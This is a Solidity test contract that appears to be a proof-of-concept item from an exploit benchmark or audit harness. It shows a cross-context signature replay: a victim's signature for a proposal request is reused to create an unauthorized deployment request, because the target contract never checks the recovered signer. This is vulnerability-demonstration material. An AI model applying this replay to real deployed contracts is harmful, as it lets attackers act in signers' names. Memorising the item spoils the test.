// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_232_L00_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address attacker = address(0xBAD);
        _attacker(attacker);

        string memory base64RecParam = "data:image/png;base64,testdata";
        string memory serverURL = "https://example.com";
        bytes32 projectId1 = keccak256(abi.encodePacked("ReplayAttackTest1"));
        bytes32 projectId2 = keccak256(abi.encodePacked("ReplayAttackTest2"));

        // Victim signs a proposal request for projectId1
        bytes32 digest1 = blueprint.getRequestProposalDigest(projectId1, base64RecParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest1);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Legitimate first use
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequestWithSig(projectId1, base64RecParam, serverURL, sig);

        uint256 beforeCount = blueprint.totalDeploymentRequest();

        // Replay the same signature in the deployment-with-sig entrypoint for a different project.
        // The digest differs, so recovery yields a bogus address, but the contract never checks the
        // signer against anything: the action still executes (cross-context signature reuse).
        vm.prank(attacker);
        bytes32 requestID2 = blueprint.createProjectIDAndDeploymentRequestWithSig(
            projectId2, base64RecParam, serverURL, sig
        );

        // Harmful outcome: replayed signature executed an unauthorized deployment request
        assertTrue(requestID2 != 0, "replay blocked");
        assertGt(blueprint.totalDeploymentRequest(), beforeCount, "no deployment request created");
    }
}
